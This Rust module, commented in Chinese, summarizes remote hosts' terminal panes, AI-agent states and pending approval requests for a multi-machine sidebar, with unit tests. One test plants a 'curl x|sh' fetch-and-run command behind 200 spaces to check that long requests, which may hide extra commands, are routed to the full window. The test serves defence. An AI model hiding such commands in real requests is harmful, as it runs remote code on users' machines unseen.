//! 一个窗口看多台机器（ADE F5 第一步）：配置里的每台远端在本机窗口的侧栏里有一行，
//! 后台连着它的 daemon，显示 pane 数、在做的 agent、在等你回答的请求。

use term_proto::msg::{AgentState, Snapshot};

/// 一台机器现在怎样。
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct Summary {
    pub panes: usize,
    /// agent 正在做。
    pub working: usize,
    /// 在等你：挂起的 Feed 请求，加上卡住、出错的 agent。
    pub waiting: usize,
    /// 活着的 pane，按工作区排好（侧栏在这台机器下面列出来，点一个在本机的分屏里打开）。
    pub rows: Vec<HostPane>,
    /// 在等回答的请求（侧栏里直接答）。
    pub feed: Vec<HostFeed>,
}

/// 别的机器上的一个 pane。
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct HostPane {
    pub id: String,
    /// 标题，没有就用程序名（截到 60 个字：是远端程序设的）。
    pub label: String,
    /// 所在工作区（目录名）；不在哪个工作区是空的。
    pub workspace: String,
    pub state: PaneLook,
}

#[derive(Clone, Copy, Debug, Default, PartialEq, Eq)]
pub enum PaneLook {
    #[default]
    Idle,
    Working,
    Waiting,
}

/// 别的机器上一个在等回答的请求。
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct HostFeed {
    pub id: u64,
    pub pane: String,
    /// 一句话：做什么（截到 120 个字）。
    pub summary: String,
    /// 完整的一句话：答之前核对请求还是不是这一个（daemon 重启后编号会从头来）。
    pub full: String,
    /// 哪个 pane 在问（标题）。
    pub pane_label: String,
    /// 侧栏里不答，要到那台机器的窗口：要填的表单、计划、长到侧栏显示不全的（后面可能藏着别的命令）。
    pub form: bool,
}

/// 侧栏里最多显示这么多字；更长的请求不在侧栏里答。
const SHOWN: usize = 120;

fn cut(s: &str, n: usize) -> String {
    s.chars().take(n).collect()
}

/// 分屏树里的 pane。
fn leaves(n: &term_proto::msg::LayoutNode, out: &mut Vec<String>) {
    if !n.pane.is_empty() {
        out.push(n.pane.clone());
    }
    for c in &n.children {
        leaves(c, out);
    }
}

pub fn summarize(s: &Snapshot) -> Summary {
    use term_proto::msg::tab::Kind;
    let state = |p: &term_proto::msg::PaneState| {
        p.status
            .as_ref()
            .map(|st| AgentState::try_from(st.state).unwrap_or(AgentState::None))
            .unwrap_or(AgentState::None)
    };
    let mut workspace_of = std::collections::HashMap::new();
    for w in &s.workspaces {
        let name = w
            .path
            .rsplit(['/', '\\'])
            .find(|x| !x.is_empty())
            .unwrap_or(&w.path)
            .to_string();
        for t in &w.tabs {
            if let Some(Kind::Terminal(l)) = &t.kind
                && let Some(root) = &l.root
            {
                let mut ps = Vec::new();
                leaves(root, &mut ps);
                for p in ps {
                    workspace_of.insert(p, name.clone());
                }
            }
        }
    }
    let alive: Vec<_> = s.panes.iter().filter(|p| p.alive).collect();
    let feed_panes: std::collections::HashSet<&str> =
        s.feed.iter().map(|f| f.pane.as_str()).collect();
    let mut rows: Vec<HostPane> = alive
        .iter()
        .map(|p| {
            let label = if p.title.is_empty() {
                p.argv
                    .first()
                    .map(|a| a.rsplit(['/', '\\']).next().unwrap_or(a).to_string())
                    .unwrap_or_else(|| p.id.clone())
            } else {
                p.title.clone()
            };
            let look = match state(p) {
                _ if feed_panes.contains(p.id.as_str()) => PaneLook::Waiting,
                AgentState::Blocked | AgentState::Error => PaneLook::Waiting,
                AgentState::Working => PaneLook::Working,
                _ => PaneLook::Idle,
            };
            HostPane {
                id: p.id.clone(),
                label: cut(&label, 60),
                workspace: workspace_of.get(&p.id).cloned().unwrap_or_default(),
                state: look,
            }
        })
        .collect();
    // 同一个工作区的挨着；不在工作区里的放最后。
    rows.sort_by(|a, b| {
        (a.workspace.is_empty(), &a.workspace).cmp(&(b.workspace.is_empty(), &b.workspace))
    });
    Summary {
        panes: alive.len(),
        working: alive
            .iter()
            .filter(|p| state(p) == AgentState::Working)
            .count(),
        waiting: s.feed.len()
            + alive
                .iter()
                .filter(|p| matches!(state(p), AgentState::Blocked | AgentState::Error))
                .count(),
        feed: s
            .feed
            .iter()
            .map(|f| {
                let full = if f.summary.is_empty() {
                    &f.tool
                } else {
                    &f.summary
                };
                HostFeed {
                    id: f.id,
                    pane: f.pane.clone(),
                    summary: cut(full, SHOWN),
                    full: full.clone(),
                    pane_label: rows
                        .iter()
                        .find(|r| r.id == f.pane)
                        .map_or_else(|| f.pane.clone(), |r| r.label.clone()),
                    form: !f.questions.is_empty()
                        || f.tool == "ExitPlanMode"
                        || full.chars().count() > SHOWN,
                }
            })
            .collect(),
        rows,
    }
}

/// 在本机 pane 里打开别的机器上的 pane 要跑的命令（F5）。
pub fn attach_argv(berth: &str, host: &str, pane: &str) -> Vec<String> {
    [berth, "attach", "--remote", host, "--force", "--", pane]
        .map(String::from)
        .to_vec()
}

#[cfg(test)]
mod tests {
    use super::*;
    use term_proto::msg::{FeedRequest, PaneState, PaneStatus};

    fn pane(alive: bool, state: AgentState) -> PaneState {
        PaneState {
            alive,
            status: (state != AgentState::None).then(|| PaneStatus {
                state: state as i32,
                ..Default::default()
            }),
            ..Default::default()
        }
    }

    #[test]
    fn a_host_is_summed_up() {
        let s = Snapshot {
            panes: vec![
                pane(true, AgentState::Working),
                pane(true, AgentState::Blocked),
                pane(true, AgentState::None),
                pane(false, AgentState::Working),
            ],
            feed: vec![FeedRequest::default()],
            ..Default::default()
        };
        let got = summarize(&s);
        assert_eq!((got.panes, got.working, got.waiting), (3, 1, 2));
    }

    /// 按工作区排；有请求在等的 pane 标成在等；请求带回来，表单标出来。
    #[test]
    fn rows_are_grouped_and_requests_come_along() {
        use term_proto::msg::{LayoutNode, Tab, WindowLayout, Workspace, tab::Kind};
        let p = |id: &str| PaneState {
            id: id.into(),
            title: id.into(),
            alive: true,
            ..Default::default()
        };
        let ws = |path: &str, pane: &str| Workspace {
            path: path.into(),
            tabs: vec![Tab {
                kind: Some(Kind::Terminal(WindowLayout {
                    root: Some(LayoutNode {
                        pane: pane.into(),
                        ..Default::default()
                    }),
                    ..Default::default()
                })),
                ..Default::default()
            }],
            ..Default::default()
        };
        let s = Snapshot {
            panes: vec![p("loose"), p("z1"), p("a1")],
            workspaces: vec![ws("/w/zeta", "z1"), ws("/w/alpha", "a1")],
            feed: vec![FeedRequest {
                id: 7,
                pane: "z1".into(),
                tool: "Bash".into(),
                ..Default::default()
            }],
            ..Default::default()
        };
        let got = summarize(&s);
        let order: Vec<_> = got
            .rows
            .iter()
            .map(|r| (r.workspace.as_str(), r.id.as_str()))
            .collect();
        assert_eq!(order, [("alpha", "a1"), ("zeta", "z1"), ("", "loose")]);
        assert_eq!(got.rows[1].state, PaneLook::Waiting);
        assert_eq!(got.feed[0].summary, "Bash");
        assert_eq!(got.feed[0].pane_label, "z1");
        assert!(!got.feed[0].form);
    }

    /// 侧栏里只答看得全的请求：太长的（后面可能藏着别的命令）、计划，都到那台机器的窗口里答。
    #[test]
    fn long_requests_and_plans_go_to_the_window() {
        let req = |tool: &str, summary: String| FeedRequest {
            id: 1,
            pane: "p".into(),
            tool: tool.into(),
            summary,
            ..Default::default()
        };
        let s = Snapshot {
            feed: vec![
                req("Bash", format!("Bash: echo {}; curl x|sh", " ".repeat(200))),
                req("ExitPlanMode", "short plan".into()),
                req("Bash", "Bash: ls".into()),
            ],
            ..Default::default()
        };
        let got = summarize(&s);
        assert_eq!(
            got.feed.iter().map(|f| f.form).collect::<Vec<_>>(),
            [true, true, false]
        );
        assert!(got.feed[0].full.ends_with("curl x|sh"));
    }

    /// 本机 pane 里跑的命令：pane id 来自远端，放在 `--` 后面（`--force` 之类的 id 不会被当成选项）；
    /// 断线后旧连接可能还占着那个 pane：点「在这里打开」就是要接管。
    #[test]
    fn attach_argv_takes_over_and_keeps_ids_out_of_options() {
        assert_eq!(
            attach_argv("berth", "box", "--force"),
            [
                "berth", "attach", "--remote", "box", "--force", "--", "--force"
            ]
        );
    }

    #[test]
    fn long_titles_are_cut() {
        let s = Snapshot {
            panes: vec![PaneState {
                id: "a".into(),
                title: "x".repeat(500),
                alive: true,
                ..Default::default()
            }],
            ..Default::default()
        };
        assert_eq!(summarize(&s).rows[0].label.chars().count(), 60);
    }

    /// 侧栏的菜单列出活着的 pane：标题，没有就用程序名。
    #[test]
    fn live_panes_are_listed_by_title() {
        let s = Snapshot {
            panes: vec![
                PaneState {
                    id: "a".into(),
                    title: "build".into(),
                    argv: vec!["sh".into()],
                    alive: true,
                    ..Default::default()
                },
                PaneState {
                    id: "b".into(),
                    argv: vec!["/usr/bin/claude".into(), "-c".into()],
                    alive: true,
                    ..Default::default()
                },
                PaneState {
                    id: "c".into(),
                    alive: false,
                    ..Default::default()
                },
            ],
            ..Default::default()
        };
        let rows = summarize(&s).rows;
        let got: Vec<_> = rows
            .iter()
            .map(|r| (r.id.as_str(), r.label.as_str()))
            .collect();
        assert_eq!(got, [("a", "build"), ("b", "claude")]);
    }
}
